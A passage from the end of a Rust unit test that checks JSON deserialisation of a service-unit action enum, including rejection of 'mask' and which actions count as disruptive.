            serde_json::from_str::<UnitAction>("\"restart\"").unwrap(),
            UnitAction::Restart
        );
        assert!(serde_json::from_str::<UnitAction>("\"mask\"").is_err());
        assert!(UnitAction::Stop.is_disruptive());
        assert!(!UnitAction::Start.is_disruptive());
        assert!(!UnitAction::Enable.is_disruptive());
    }
}
